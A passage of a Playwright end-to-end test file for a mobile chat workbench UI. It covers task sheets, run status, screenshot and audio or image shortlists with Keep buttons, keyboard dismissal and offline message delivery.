      await until(async () => (await page.textContent('#ts-body')).includes('r1 bash     pytest -q'))
      const log = await page.evaluate(() => { const l = document.querySelector<HTMLElement>('.ts-log')!
        return { text: l.textContent, end: l.scrollHeight - l.scrollTop - l.clientHeight, over: l.scrollHeight > l.clientHeight } })
      if (!log.text!.includes('r1 read     src/f39.py\n') || log.text!.includes('/worktree/')) throw new Error('the log says: ' + log.text!.slice(0, 200))
      if (!log.over || log.end > 2) throw new Error('the log is not at its newest row: ' + JSON.stringify(log))
      // #1559: a task's own status write wakes the stream, no chat write needed, and the open Log
      // follows its new rows, still at its end
      appendFileSync(join(t, 'events.jsonl'), JSON.stringify({ kind: 'tool', round: 1, tool: 'bash', brief: 'pytest -q again', ok: true, ts: Date.now() / 1000 }) + '\n')
      writeFileSync(join(t, 'status.json'), JSON.stringify({ phase: 'review', round: 1, last: 'tests pass', updated_at: Date.now() / 1000 }))
      await until(async () => (await page.textContent('#ts-body')).includes('r1 bash     pytest -q again'), 10000)
      if (await page.evaluate(() => { const l = document.querySelector<HTMLElement>('.ts-log')!; return l.scrollHeight - l.scrollTop - l.clientHeight }) > 2)
        throw new Error('the Log left its newest row')
      // #1559's review (2026-11-26): a reader scrolled up the Log stays there through a step's
      // refetch; the new <pre> started at the top, the oldest row, on every tool call
      const up = await page.evaluate(() => { const l = document.querySelector<HTMLElement>('.ts-log')!
        l.scrollTop = Math.floor((l.scrollHeight - l.clientHeight) / 2); return l.scrollTop })
      appendFileSync(join(t, 'events.jsonl'), JSON.stringify({ kind: 'tool', round: 1, tool: 'bash', brief: 'pytest -q third', ok: true, ts: Date.now() / 1000 }) + '\n')
      writeFileSync(join(t, 'status.json'), JSON.stringify({ phase: 'review', round: 1, last: 'tests pass', updated_at: Date.now() / 1000 + 1 }))
      await until(async () => (await page.textContent('#ts-body')).includes('r1 bash     pytest -q third'), 10000)
      const kept = await page.evaluate(() => document.querySelector<HTMLElement>('.ts-log')!.scrollTop)
      if (up < 20 || Math.abs(kept - up) > 1) throw new Error(`the Log's scroll went from ${up} to ${kept}`)
      if (await page.evaluate(() => window.pwned)) throw new Error('agent text ran as markup')
      if (!(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth))) throw new Error('the page scrolls sideways')
      // #1339: Reply is pinned to the sheet's foot, and under it the next steps of a task in review
      await page.click('#ts-tabs [data-part="summary"]')
      await until(async () => (await page.textContent('#ts-body')).includes('Full report, round 1'))
      const foot = await page.evaluate(() => ({ reply: document.getElementById('ts-reply')!.getBoundingClientRect().bottom,
        sheet: document.getElementById('task-sheet')!.getBoundingClientRect().bottom, h: innerHeight,
        next: [...document.querySelectorAll('#ts-next .chip')].map(c => c.textContent) }))
      if (foot.reply > Math.min(foot.sheet, foot.h) + 1 || foot.next.join() !== 'Review it') throw new Error('the foot: ' + JSON.stringify(foot))
      // the tabs are one Tab stop, the arrows moving between them and showing each (#1339)
      const tabs = () => page.evaluate(() => ({ at: (document.activeElement as HTMLElement).dataset.part,
        stops: [...document.querySelectorAll<HTMLElement>('#ts-tabs [data-part]')].map(b => b.tabIndex).join() }))
      await page.focus('#ts-tabs [data-part="summary"]'); await page.keyboard.press('ArrowRight')
      await until(async () => { const t = await tabs(); return t.at === 'diff' && t.stops === '-1,0,-1' && (await page.textContent('#ts-body')).includes('README.md | ') })
        .catch(async () => { throw new Error(JSON.stringify(await tabs())) })
      await page.keyboard.press('Home')
      await until(async () => { const t = await tabs(); return t.at === 'summary' && t.stops === '0,-1,-1' && (await page.textContent('#ts-body')).includes('Full report') })
      await page.click('#ts-reply')
      await until(async () => (await page.textContent('#about-text')) === 'Replying about fix-sheet')
      if (await page.locator('#task-sheet').isVisible()) throw new Error('the sheet stayed open')
      await page.fill('#input', 'is it on track?')
      await page.click('#send')
      await until(() => { const r = messages().at(-1); return r && r.text === 'is it on track?' && r.about })
      if (JSON.stringify(messages().at(-1).about) !== JSON.stringify({ task: 'fix-sheet' })) throw new Error(JSON.stringify(messages().at(-1).about))
      await until(async () => (await page.$$eval('.about-tag', (x: Element[]) => x.at(-1)?.textContent)) === 'About fix-sheet')
      // a failed task leads with what happened, and its next steps fill the box, tagged (#1339)
      writeFileSync(join(t, 'status.json'), JSON.stringify({ phase: 'failed', round: 1, last: 'opencode exited 1', updated_at: Date.now() / 1000 }))
      writeFileSync(join(t, 'rounds/1/summary.md'), `task fix-sheet\nopencode exited 1 (see ${t}/runner.log)\n\nagent's summary:\n(the agent wrote no final message)\n\nfiles changed:\n(none)\n`)
      wb('chat', 'reply', '--text', 'fix-sheet failed.')
      await page.click('#tasks')
      await until(async () => (await page.textContent('.ts-row:has-text("fix-sheet")')).includes('· failed'))
      await page.click('.ts-row:has-text("fix-sheet")')
      await until(async () => (await page.textContent('.ts-happened')) === 'The agent stopped before writing anything (OpenCode exited).')
      // what happened says the cause, so the status's last line, its same words, isn't said again (#1339)
      const lead = await page.evaluate(() => [...document.querySelectorAll('#ts-body > *:not(.ts-full)')].map(e => e.textContent).join('\n'))
      if (lead.includes('opencode exited 1')) throw new Error('the cause said twice: ' + lead)
      const next = await page.$$eval('#ts-next .chip', (x: Element[]) => x.map(c => c.textContent).join())
      if (next !== 'Why did it fail?,Try it again,Discard it') throw new Error('the next steps: ' + next)
      await page.click('#ts-next .chip:has-text("Why did it fail?")')
      await until(async () => (await page.inputValue('#input')) === 'Why did it fail?' && (await page.textContent('#about-text')) === 'Replying about fix-sheet')
      if (await page.locator('#task-sheet').isVisible()) throw new Error('the sheet stayed open')
      await page.click('#about-x'); await page.fill('#input', '')
      // #1779: a next step tapped after typing goes after the typed words, saved, and the about
      // pending under them stays (the tap replaced the message, its draft and its about)
      await page.evaluate(() => localStorage.setItem('wb-chat-about', JSON.stringify({ task: 'fix-sheet', n: 1, step: 1 })))
      await page.reload()
      await until(async () => (await page.textContent('#about-text')) === 'Replying about fix-sheet, step 1')
      await page.fill('#input', 'the timeout again')
      await page.click('#tasks')
      await page.click('.ts-row:has-text("fix-sheet")')
      await page.click('#ts-next .chip:has-text("Try it again")')
      const typed = 'the timeout again\n\nTry it again'
      await until(async () => (await page.inputValue('#input')) === typed && await page.locator('#task-sheet').isHidden())
      if (await page.evaluate(() => localStorage.getItem('wb-chat-draft')) !== JSON.stringify(typed)) throw new Error('the saved draft differs')
      if ((await page.textContent('#about-text')) !== 'Replying about fix-sheet, step 1') throw new Error('the about: ' + await page.textContent('#about-text'))
      await page.click('#about-x'); await page.fill('#input', '')
      // the #1779 review: under ANOTHER task's pending about, the kept about would carry fix-sheet's
      // 'Try it again' to that task, so the words name fix-sheet (A's about and the typed words stay)
      await page.evaluate(() => localStorage.setItem('wb-chat-about', JSON.stringify({ task: 'old-build', n: 2, step: 2 })))
      await page.reload()
      await until(async () => (await page.textContent('#about-text')) === 'Replying about old-build, step 2')
      await page.fill('#input', 'the build broke here')
      for (let i = 0; i < 2; i++) {  // a second tap adds nothing
        await page.click('#tasks')
        await page.click('.ts-row:has-text("fix-sheet")')
        await page.click('#ts-next .chip:has-text("Try it again")')
        await until(async () => await page.locator('#task-sheet').isHidden())
      }
      const named = 'the build broke here\n\nTry it again (task fix-sheet)'
      if ((await page.inputValue('#input')) !== named) throw new Error('the box holds ' + JSON.stringify(await page.inputValue('#input')))
      if ((await page.textContent('#about-text')) !== 'Replying about old-build, step 2') throw new Error('the about: ' + await page.textContent('#about-text'))
      await page.click('#about-x'); await page.fill('#input', '')
      // another view opens a task's sheet by the window event `wb:open-task` (#1339: Stats' Running rows)
      await goTo('stats')
      await page.evaluate(() => dispatchEvent(new CustomEvent('wb:open-task', { detail: { task: 'fix-sheet' } })))
      await until(async () => (await page.evaluate(() => document.body.dataset.view)) === 'chat' && await page.locator('#task-sheet').isVisible()
        && (await page.textContent('#ts-name')) === 'fix-sheet' && (await page.textContent('#ts-body')).includes('The agent stopped'))
      await page.keyboard.press('Escape')
      await until(async () => await page.locator('#task-sheet').isHidden())
    } finally {
      rmSync(t, { recursive: true, force: true }); rmSync(repo, { recursive: true, force: true })
    }
    wb('chat', 'reply', '--text', 'Done with fix-sheet.')
    await until(async () => await page.locator('#tasks').isHidden())
  })
  await check('the runs strip names each run and its progress; a tap opens its Settings row, whose Summary and Stop run wb (#1278)', async () => {
    // #1278's S12: a deep workflow seen from the phone: its flow, phase, stages and spend over the
    // thread; its Summary (wb run report) drawn as text under its row, its Stop said to its session
    const d = join(home, 'state/runs/night')
    mkdirSync(d, { recursive: true })
    const flow = JSON.parse(readFileSync(join(ROOT, 'agent/flows/audit.json'), 'utf8'))
    writeFileSync(join(d, 'run.json'), JSON.stringify({ name: 'night', flow, flow_name: 'audit', params: { areas: ['a.py'] },
      created: Date.now() / 1000 }))
    writeFileSync(join(d, 'status.json'), JSON.stringify({ phase: 'running', why: '', updated_at: Date.now() / 1000,
      stages: { find: { done: 1, running: 2, null: 0 } }, spent_usd: 0.25, budget_usd: 2 }))
    try {
      wb('chat', 'reply', '--text', 'Started run night.')  // a chat change wakes the stream
      await until(async () => (await page.textContent('#runs')) === 'Run: night (audit) · running · find 1/3 · $0.25 of $2.00')
      const width = await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)
      if (!width) throw new Error('the page scrolls sideways')
      // Settings opened once in this page (its rows loaded), then the chat: the tap's second
      // visit, which landed at the top of Settings (#1527, 2026-11-26)
      await goTo('settings')
      await until(async () => (await page.locator('.set-card[data-group="workflows"]').count()) === 1)
      await goTo('chat')
      await page.click('#runs')
      await until(() => page.evaluate(() => document.body.dataset.view === 'settings'))
      const row = page.locator('#settings-rows .set-row[data-key="run-night"]')
      await until(async () => (await row.count()) === 1)
      if (!(await row.textContent()).includes('flow audit · running (no driver) · find: 1 done, 2 running · $0.25 of $2.00'))
        throw new Error('the row says: ' + await row.textContent())
      if (!(await page.locator('.set-card[data-group="workflows"]').isVisible())) throw new Error('the workflows group is not shown')
      // in view, not only shown: on that second visit the card stayed 2,000 px down on a phone
      const inView = () => page.evaluate(() => {
        const top = document.querySelector('.set-card[data-group="workflows"]')!.getBoundingClientRect().top
        return top >= 0 && top < innerHeight
      })
      try { await until(inView, 3000) } catch { throw new Error('the workflows card is out of view') }
      await row.locator('button[data-value="summary"]').click()
      await until(async () => (await row.locator('pre.set-detail').count()) === 1)
      const detail = await row.locator('pre.set-detail').textContent()
      if (!detail.startsWith('run night · flow audit · running')) throw new Error('the summary says: ' + detail)
      await row.locator('button[data-value="stop"]').click()
      await until(() => JSON.parse(readFileSync(join(d, 'status.json'), 'utf8')).phase === 'stopped')
      // waited for: wb run stop writes the phase, stops the driver and the items, and only then the
      // notice, so the file read at once was not there yet on a slow machine (ENOENT, one core, 2026-12-07)
      const notices = () => existsSync(join(home, 'state/notify.jsonl'))
        ? readFileSync(join(home, 'state/notify.jsonl'), 'utf8').trim().split('\n').filter(Boolean).map(l => JSON.parse(l)) : []
      await until(() => notices().some(n => n.run === 'night' && n.kind === 'run_stopped')).catch(() => { throw new Error('the stop told no one') })
      await until(async () => (await row.locator('button[data-value="stop"]').count()) === 0)  // stopped: nothing to stop
      await goTo('chat')
      wb('chat', 'reply', '--text', 'Stopped run night.')  // the strip moves with the chat's state, as the tasks' does
      await until(async () => (await page.textContent('#runs')).startsWith('Run: night (audit) · stopped'))
    } finally { rmSync(d, { recursive: true, force: true }) }
    wb('chat', 'reply', '--text', 'Run night closed.')
    await until(async () => await page.locator('#runs').isHidden())
  })
  await check("wb shot's pair: both images labelled, one above the other on a phone, a reply tied to their step", async () => {
    const d = join(home, 'state/tasks/fix-nav/shots/1')
    mkdirSync(d, { recursive: true })
    for (const side of ['base', 'candidate']) copyFileSync(join(ROOT, 'workbench/chat_static/icon-192.png'), join(d, side + '.png'))
    const of = (side: string) => ({ rev: side === 'base' ? '1a2b3c4d5e6f' : '9f8e7d6c5b4a', image: join(d, side + '.png') })
    writeFileSync(join(d, 'shots.json'), JSON.stringify({ step: 1, round: 2, viewport: '390x844', base: of('base'), candidate: of('candidate') }))
    const shots = { task: 'fix-nav', n: 1, step: 1, round: 2, viewport: '390x844',
      base: { rev: '1a2b3c4d5e6f', image: true }, candidate: { rev: '9f8e7d6c5b4a', image: true } }
    appendFileSync(join(home, 'state/chat/messages.jsonl'), JSON.stringify({ id: 'shots-1', ts: Date.now() / 1000, from: 'claude',
      text: 'screenshots of fix-nav. Reply here to send feedback on it.', shots }) + '\n')
    await page.reload()
    await until(async () => (await page.$$eval('.shots img', (im: HTMLImageElement[]) => im.filter(i => i.complete && i.naturalWidth > 0).length)) === 2)
    const caps = await page.$$eval('.shots figcaption', (c: Element[]) => c.map(x => x.textContent))
    if (caps.join('|') !== 'Base · 1a2b3c4d5e|Candidate · 9f8e7d6c5b') throw new Error(caps.join('|'))
    const said = await page.textContent('.shots-of')
    if (!said.includes('fix-nav · step 1 · round 2 · 390x844')) throw new Error(said)
    const [a, b] = await page.$$eval('.shots figure', (f: Element[]) => f.map(x => x.getBoundingClientRect().toJSON()))
    if (!(b.top >= a.bottom)) throw new Error('side by side on a phone')
    const width = await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)
    if (!width) throw new Error('the page scrolls sideways')
    // Claude's words revealed in full first: the bubble growing over the pair moved the button
    // from under the tap on a slow runner (#1223), as it did Keep's (#397)
    await until(async () => (await page.locator('.bubble.flowing').count()) === 0)
    await page.click('text=Reply about these')
    await until(async () => (await page.textContent('#about-text')) === 'Replying about fix-nav, step 1')
    await page.fill('#input', 'the menu overlaps the logo')
    await page.click('#send')
    await until(() => { const rows = messages(); const r = rows.at(-1); return r && r.text === 'the menu overlaps the logo' && r.about })
    const r = messages().at(-1)
    if (JSON.stringify(r.about) !== JSON.stringify({ task: 'fix-nav', n: 1, step: 1, round: 2 })) throw new Error(JSON.stringify(r.about))
    if (!(await page.locator('#about').isHidden())) throw new Error('still replying about them')
    await until(async () => (await page.$$eval('.about-tag', (t: Element[]) => t.at(-1)?.textContent)) === 'About fix-nav, step 1')
  })
  await check('a pair whose screenshots were dropped with its archived task says they expired, not that they failed (#821)', async () => {
    const d = join(home, 'state/tasks/fix-old/shots/1')
    mkdirSync(d, { recursive: true })
    writeFileSync(join(d, 'shots.json'), JSON.stringify({ step: 1, round: 1, viewport: '390x844',
      base: { rev: 'aaaaaaaaaaaa', ok: true, pruned: true }, candidate: { rev: 'bbbbbbbbbbbb', ok: true, pruned: true } }))
    const pair = { task: 'fix-old', n: 1, step: 1, round: 1, viewport: '390x844',  // as recorded then
      base: { rev: 'aaaaaaaaaaaa', image: true }, candidate: { rev: 'bbbbbbbbbbbb', image: true } }
    appendFileSync(join(home, 'state/chat/messages.jsonl'), JSON.stringify({ id: 'shots-old', ts: Date.now() / 1000, from: 'claude',
      text: 'screenshots of fix-old.', shots: pair }) + '\n')
    await page.reload()
    const expired = async () => (await page.$$eval('.shots .missing', (m: Element[]) => m.map(x => x.textContent)))
      .filter((t: string) => t.includes('This screenshot has expired')).length
    await until(async () => (await expired()) === 2)
  })
  await check("wb audio's shortlist: each take plays from its blob, with its checks, and Keep sends the pick (#397)", async () => {
    const d = join(home, 'takes'); mkdirSync(d, { recursive: true })
    const wav = (secs: number, rate = 8000) => {  // a 440 Hz tone, 16-bit mono PCM
      const n = secs * rate, b = Buffer.alloc(44 + 2 * n)
      b.write('RIFF', 0); b.writeUInt32LE(36 + 2 * n, 4); b.write('WAVEfmt ', 8); b.writeUInt32LE(16, 16)
      b.writeUInt16LE(1, 20); b.writeUInt16LE(1, 22); b.writeUInt32LE(rate, 24); b.writeUInt32LE(2 * rate, 28)
      b.writeUInt16LE(2, 32); b.writeUInt16LE(16, 34); b.write('data', 36); b.writeUInt32LE(2 * n, 40)
      for (let i = 0; i < n; i++) b.writeInt16LE(Math.round(8000 * Math.sin(2 * Math.PI * 440 * i / rate)), 44 + 2 * i)
      return b
    }
    const clips = [1, 2].map(i => {
      const p = join(d, `a-door-slam-${i}.wav`)
      writeFileSync(p, wav(i))
      writeFileSync(join(d, `a-door-slam-${i}.json`), JSON.stringify({ text: 'a door slam', kind: 'sfx', seed: i, engine: 'fx',
        duration: i, peak_db: -12.3, clipped: 0, lead: 0, tail: 0, gaps: [] }))
      return p
    })
    wb('chat', 'listen', ...clips, '--text', 'Two takes of the door. Take 1 has the cleaner tail.')
    await until(async () => (await page.locator('.take audio').count()) === 2)
    await until(async () => (await page.$$eval('.take audio', (a: HTMLAudioElement[]) => a.filter(x => x.src.startsWith('blob:') && x.readyState >= 1).length)) === 2)
    const secs = await page.$$eval('.take audio', (a: HTMLAudioElement[]) => a.map(x => Math.round(x.duration)))
    if (secs.join(',') !== '1,2') throw new Error('durations ' + secs.join(','))
    const caps = await page.$$eval('.take figcaption', (c: Element[]) => c.map(x => x.textContent))
    if (caps.join('|') !== 'Take 1 · a-door-slam-1.wav|Take 2 · a-door-slam-2.wav') throw new Error(caps.join('|'))
    const line = await page.locator('.take .take-line').first().textContent()
    if (!line.includes('1.0 s · peak -12.3 dBFS')) throw new Error(line)
    const width = await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)
    if (!width) throw new Error('the page scrolls sideways')
    // Claude's words revealed in full first: the bubble growing under a tap moved the button away
    await until(async () => (await page.locator('.bubble.flowing').count()) === 0)
    await page.fill('#input', 'a draft kept as it was')
    await page.locator('.take .keep').nth(1).click()
    await until(() => { const r = messages().at(-1); return r && r.from === 'user' && r.about && r.about.audio })
    const r = messages().at(-1)
    if (r.text !== 'Keep take 2: a-door-slam-2.wav' || r.about.n !== 2 || r.about.path !== clips[1]) throw new Error(JSON.stringify(r))
    if ((await page.inputValue('#input')) !== 'a draft kept as it was') throw new Error('the draft was touched')
    await page.fill('#input', '')
    await until(async () => (await page.$$eval('.about-tag', (t: Element[]) => t.at(-1)?.textContent)) === 'Kept take 2 · a-door-slam-2.wav')
    // which take is kept comes from the thread: it said "Keep this one" on every take, the kept one too
    const keeps = () => page.$$eval('.takes', (t: Element[]) => [...t.at(-1)!.querySelectorAll('.keep')].map(b => b.textContent).join('|'))
    await until(async () => (await keeps()) === 'Keep this instead|Kept')
    await page.reload()
    await until(async () => (await keeps()) === 'Keep this instead|Kept')
  })
  await check("an image shortlist: numbered tiles, 2 across on a phone, pixel art scaled whole, Keep and the kept state from the thread, Reply about these (Studio)", async () => {
    const d = join(home, 'art'); mkdirSync(d, { recursive: true })
    const art = [['knight-a.png', png(16, 16, [217, 119, 87, 255])], ['knight-b.png', png(24, 24, [40, 90, 160, 128])],
      ['castle.png', png(600, 400, [90, 140, 80, 255])]].map(([name, data]) => { const p = join(d, name as string); writeFileSync(p, data as Buffer); return p })
    wb('chat', 'listen', ...art, '--check', '16×16 · 1 colour · palette exact', '--text', 'Your call: which knight? I\'d keep 2.')
    await until(async () => (await page.$$eval('.picks', (p: Element[]) => p.at(-1)!.querySelectorAll('img.pick-img').length)) === 3)
    // the newest shortlist's (each run of the test adds one); a function Playwright sends whole, no eval in the page (its CSP)
    const last = (fn: (p: Element[]) => any) => page.$$eval('.picks', fn)
    await until(async () => (await last((p: Element[]) => [...p.at(-1)!.querySelectorAll('img')].filter((i: any) => i.complete && i.naturalWidth > 0).length)) === 3)
    const badges = await last((p: Element[]) => [...p.at(-1)!.querySelectorAll('.pick-n')].map(x => x.textContent).join('|'))
    if (badges !== '1|2|3') throw new Error('badges ' + badges)
    const lines = await last((p: Element[]) => [...p.at(-1)!.querySelectorAll('.pick-line')].map(x => x.textContent).join('|'))
    if (lines !== '16×16 · 1 colour · palette exact|24×24|600×400') throw new Error('lines ' + lines)
    // pixel art at a whole-number scale, its pixels square; the big render fitted, smoothed
    const imgs = await last((p: Element[]) => [...p.at(-1)!.querySelectorAll('img')].map((i: any) => {
      const r = i.getBoundingClientRect(), f = i.parentElement.getBoundingClientRect()
      return { w: r.width, h: r.height, px: i.classList.contains('pixelated'), fits: r.width <= f.width + 0.5 && r.height <= f.height + 0.5 }
    }))
    if (!(imgs[0].px && imgs[0].w >= 32 && imgs[0].w % 16 === 0 && imgs[0].w === imgs[0].h)) throw new Error('16 px: ' + JSON.stringify(imgs[0]))
    if (!(imgs[1].px && imgs[1].w % 24 === 0)) throw new Error('24 px: ' + JSON.stringify(imgs[1]))
    if (imgs[2].px || !imgs.every((i: any) => i.fits)) throw new Error('600 px: ' + JSON.stringify(imgs))
    const boxes = await last((p: Element[]) => [...p.at(-1)!.querySelectorAll('.pick')].map(x => x.getBoundingClientRect().toJSON()))
    const across = boxes.filter((x: any) => Math.abs(x.top - boxes[0].top) < 1).length
    if (across !== (desktop ? 3 : 2)) throw new Error(`${across} across`)
    if (!(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth))) throw new Error('the page scrolls sideways')
    await until(async () => (await page.locator('.bubble.flowing').count()) === 0)
    await page.fill('#input', 'a draft kept as it was')
    await page.locator('.picks').last().locator('.pick').nth(1).locator('.keep').click()
    await until(() => { const r = messages().at(-1); return r && r.from === 'user' && r.about && r.about.images })
    const r = messages().at(-1)
    if (r.text !== 'Keep 2: knight-b.png' || r.about.n !== 2 || r.about.path !== art[1]) throw new Error(JSON.stringify(r))
    if ((await page.inputValue('#input')) !== 'a draft kept as it was') throw new Error('the draft was touched')
    await page.fill('#input', '')
    const keeps = () => last((p: Element[]) => [...p.at(-1)!.querySelectorAll('.pick')].map(t => (t.classList.contains('kept') ? '*' : '') + t.querySelector('.keep')!.textContent).join('|'))
    await until(async () => (await keeps()) === 'Keep this instead|*Kept|Keep this instead')
    await until(async () => (await page.$$eval('.about-tag', (t: Element[]) => t.at(-1)?.textContent)) === 'Kept image 2 · knight-b.png')
    await page.reload()
    await until(async () => (await keeps()) === 'Keep this instead|*Kept|Keep this instead')
    await until(async () => (await page.locator('.bubble.flowing').count()) === 0)
    await page.locator('.picks').last().locator('text=Reply about these').click()
    await until(async () => (await page.textContent('#about-text')) === 'Replying about these 3 images')
    await page.fill('#input', 'all a little dark')
    await page.click('#send')
    await until(() => { const r = messages().at(-1); return r && r.text === 'all a little dark' && r.about })
    const about = messages().at(-1).about
    if (about.count !== 3 || JSON.stringify(about.paths) !== JSON.stringify(art) || 'n' in about) throw new Error(JSON.stringify(about))
    await until(async () => (await page.$$eval('.about-tag', (t: Element[]) => t.at(-1)?.textContent)) === 'About 3 images')
  })
  await check("a sprite wider than a phone's half takes a whole row at 1x, still pixelated, never shrunk and blurred (the PR D review)", async () => {
    const d = join(home, 'art'); mkdirSync(d, { recursive: true })
    const art = [['boss.png', png(200, 200, [120, 60, 160, 255])], ['coin.png', png(16, 16, [230, 190, 40, 255])]]
      .map(([name, data]) => { const p = join(d, name as string); writeFileSync(p, data as Buffer); return p })
    wb('chat', 'listen', ...art, '--text', 'The boss and its coin.')
    const last = (fn: (p: Element[]) => any) => page.$$eval('.picks', fn)
    await until(async () => (await last((p: Element[]) => [...p.at(-1)!.querySelectorAll('img.pick-img')].filter((i: any) => i.complete && i.naturalWidth > 0).length)) === 2)
    const imgs = await last((p: Element[]) => [...p.at(-1)!.querySelectorAll('img')].map((i: any) => {
      const r = i.getBoundingClientRect(), f = i.parentElement.getBoundingClientRect()
      return { w: r.width, h: r.height, px: i.classList.contains('pixelated'), fits: r.width <= f.width + 0.5 && r.height <= f.height + 0.5 }
    }))
    if (!(imgs[0].px && imgs[0].w === 200 && imgs[0].h === 200 && imgs[0].fits)) throw new Error('200 px: ' + JSON.stringify(imgs[0]))
    if (!(imgs[1].px && imgs[1].w % 16 === 0 && imgs[1].fits)) throw new Error('16 px: ' + JSON.stringify(imgs[1]))
    const boxes = await last((p: Element[]) => [...p.at(-1)!.querySelectorAll('.pick')].map(x => x.getBoundingClientRect().toJSON()))
    if (Math.abs(boxes[1].top - boxes[0].top) < 1) throw new Error('2 across: the sprite\'s tile is ' + Math.round(boxes[0].width) + ' px')
    if (!(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth))) throw new Error('the page scrolls sideways')
  })
  await check('a button pressed in the thread while the box has the focus is still under the pointer at the release, so its click lands (2026-12-07)', async () => {
    // The press takes the focus from the box, the page fits again at once (settle's first timer), and
    // fit put the thread at its end every time: one a little short of it (under 60 px, so still
    // following) moved between the press and the release, the release landed on what had been under
    // the button, and the click was lost. Playwright leaves a thread so when it scrolls a button into
    // view: the image shortlist's Keep above, its tile's top cut on WebKit's iPhone once the thread
    // was 56 px shorter with no session listening (CI's browsers, run 47781489042, 2026-12-07). Here
    // the press and the release are apart, the page's timers run between them. Tried until it holds:
    // a state that arrives between the two draws the thread at its end, which is no fit's doing
    const mark = `press-${Date.now().toString(36)}`
    for (const n of ['one', 'two', 'three']) wb('chat', 'reply', '--text', `${mark} ${n}`)
    await until(async () => (await page.locator('.row.claude .bubble').last().textContent()) === `${mark} three`)
    await until(async () => (await page.locator('.bubble.flowing').count()) === 0)
    const short = () => page.evaluate(() => { const s = document.getElementById('scroll')!; return s.scrollHeight - s.clientHeight - s.scrollTop })
    await until(async () => Math.abs(await short()) < 2).catch(async () => { throw new Error(`the thread is ${await short()} px short of its end, the reply drawn`) })
    let said = 'never tried'
    try {
      await until(async () => {
        // the first of the three's Copy, as drawn now: a redraw may have made its line anew
        const copy = await page.locator('.row.claude', { hasText: `${mark} one` }).locator('.meta button').elementHandle()
        await page.focus('#input')
        // 40 px short of its end by no wheel and no finger, as a scroll into view leaves it
        const to = await copy.evaluate((b: HTMLElement) => {
          const s = document.getElementById('scroll')!
          s.scrollTop = s.scrollHeight - s.clientHeight - 40
          delete b.dataset.e2e
          b.addEventListener('click', () => { b.dataset.e2e = 'clicked' }, { once: true })
          const r = b.getBoundingClientRect(), x = r.x + r.width / 2, y = r.y + r.height / 2
          return { top: s.scrollTop, room: s.scrollHeight - s.clientHeight, x, y, on: document.elementFromPoint(x, y) === b, focus: document.activeElement?.id }
        })
        if (!to.on || to.focus !== 'input' || to.room < 100) { said = 'before the press: ' + JSON.stringify(to); return false }
        await page.mouse.move(to.x, to.y)
        await page.mouse.down()
        // the page's timers, then the release: the fit a lost focus asks for is the first of them
        const top = await page.evaluate(() => new Promise<number>(r => requestAnimationFrame(() => setTimeout(() => r(document.getElementById('scroll')!.scrollTop), 0))))
        await page.mouse.up()
        const click = await copy.evaluate((b: HTMLElement) => b.dataset.e2e)
        said = `the thread, at ${to.top} at the press, was at ${top} before the release, and the button's click ${click ? 'landed' : 'was lost'}`
        return Math.abs(top - to.top) < 2 && click === 'clicked'
      })
    } catch { throw new Error(said) }
    finally { await page.evaluate(() => { const s = document.getElementById('scroll')!; s.scrollTop = s.scrollHeight }) }  // at its end, as found
  })
  // the phone keyboard (2026-11-19): no browser here can raise one, so the touches are made by hand
  const touches = (moves: number[], on = 'main') => page.evaluate(([moves, on]: [number[], string]) => {
    const el = document.querySelector(on)!, r = el.getBoundingClientRect()
    const at = (y: number, x = r.left + r.width / 2) => new Touch({ identifier: 1, target: el, clientX: x, clientY: y, screenX: x, screenY: y })
    const fire = (type: string, t?: Touch) => el.dispatchEvent(new TouchEvent(type, { bubbles: true, touches: t ? [t] : [], changedTouches: [t || at(moves.at(-1)!)] }))
    fire('touchstart', at(moves[0]))
    for (const y of moves.slice(1)) fire('touchmove', at(y))
    fire('touchend')
  }, [moves, on])
  const focused = () => page.evaluate(() => document.activeElement?.id === 'input')
  if (engine === 'chromium') await check('the keyboard goes away with a swipe down or a tap on the thread, not a tap on the composer or a button', async () => {
    await page.focus('#input'); await touches([200, 230, 270])
    if (await focused()) throw new Error('a swipe down kept it')
    await page.focus('#input'); await touches([200])
    if (await focused()) throw new Error('a tap on the thread kept it')
    await page.focus('#input'); await touches([20], '#composer')
    if (!(await focused())) throw new Error('a tap on the composer put it away')
    await page.focus('#input'); await touches([10], 'main button')
    if (!(await focused())) throw new Error('a tap on a button in the thread put it away')
    await page.focus('#input'); await touches([300, 250, 200])
    if (!(await focused())) throw new Error('a swipe up put it away')
  })
  await check('once the keyboard is down the composer is back at the foot, the page unscrolled', async () => {
    await page.focus('#input')
    await page.evaluate(() => { document.body.style.transform = 'translateY(300px)'; document.body.style.height = '400px' })
    await page.evaluate(() => document.getElementById('input')!.blur())
    // the page fits again on a ladder of timers up to 1.2 s: waited for, not slept past (#1223)
    const at = () => page.evaluate(() => ({ t: document.body.style.transform, h: document.body.style.height,
      foot: Math.round(document.getElementById('composer')!.getBoundingClientRect().bottom), vh: innerHeight, y: scrollY,
      nav: document.getElementById('tabbar')!.getBoundingClientRect().toJSON() }))
    // the composer on the bar, the bar at the foot (#1284)
    const down = (a: any) => !a.t && !a.h && !a.y && Math.abs(a.foot - a.nav.top) <= 2 && Math.abs(a.nav.bottom - a.vh) <= 2
    await until(async () => down(await at())).catch(async () => { throw new Error(JSON.stringify(await at())) })
  })
  await check('two tabs offline, both closed, reopened: each message lands exactly once', async () => {
    // #199 (the 2026-11-19 audit): each tab saved its own copy of one outbox array over the
    // other's, and only the second tab's message ever reached the server
    const a = await ctx.newPage(), b = await ctx.newPage()
    for (const t of [a, b]) { t.on('pageerror', onError); await t.goto(base); await until(async () => await t.locator('#input').isEditable()) }
    await stopServer()
    for (const [t, text] of [[a, 'queued in tab one'], [b, 'queued in tab two']]) {
      await t.fill('#input', text)
      await t.click('#send')
      await until(async () => (await t.locator('.row.user.pending', { hasText: text }).count()) === 1)
    }
    await a.close(); await b.close()
    startServer()
    await until(async () => (await fetch(base)).status > 0)  // listening (WebKit's worker hid the wait)
    const c = await ctx.newPage()
    c.on('pageerror', onError)
    await c.goto(base)
    for (const text of ['queued in tab one', 'queued in tab two']) {
      await until(() => messages().filter(m => m.text === text).length === 1, 20000)
    }
    await until(async () => (await c.locator('.row.user.pending').count()) === 0, 20000)
    await sleep(1500)
    for (const text of ['queued in tab one', 'queued in tab two']) {
      const n = messages().filter(m => m.text === text).length
